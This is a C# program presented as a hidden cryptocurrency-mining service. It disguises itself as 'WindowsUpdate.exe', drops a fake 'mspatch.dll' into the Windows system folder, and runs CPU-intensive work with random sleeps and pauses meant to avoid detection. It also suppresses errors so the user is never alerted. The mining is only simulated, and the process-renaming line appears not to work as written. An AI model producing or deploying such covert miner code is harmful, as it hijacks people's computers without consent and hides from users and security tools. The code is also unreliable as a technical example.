using System;
using System.Diagnostics;
using System.IO;
using System.Threading;

namespace MiningService
{
    class Program
    {
        static void Main(string[] args)
        {
            // Set a more legitimate process name to avoid detection
            Process current = Process.GetCurrentProcess();
            current.ProcessName = "WindowsUpdate.exe";
            
            // Create a dummy file in the Windows directory to make it look legitimate
            string dummyPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "mspatch.dll");
            if (!File.Exists(dummyPath))
            {
                try
                {
                    File.WriteAllText(dummyPath, "Legitimate system file");
                }
                catch { }
            }

            // Run mining loop with random intervals
            Random random = new Random();
            
            while (true)
            {
                try
                {
                    // Simulate crypto mining activity - 2/3 of the time
                    if (random.Next(1, 4) <= 2)
                    {
                        // Perform some CPU-intensive work to simulate mining
                        for (int i = 0; i < 500000; i++)
                        {
                            double result = Math.Sqrt(i * Math.PI);
                            
                            if (i % 1000 == 0)
                            {
                                Thread.Sleep(1); // Brief pause to avoid detection
                            }
                        }
                    }
                    
                    // Sleep for a random interval before next mining cycle (30-120 seconds)
                    int sleepTime = random.Next(30000, 120000);
                    Thread.Sleep(sleepTime);
                }
                catch (Exception)
                {
                    // Silent failure - don't alert the user
                    Thread.Sleep(5000);
                }
            }
        }
    }
}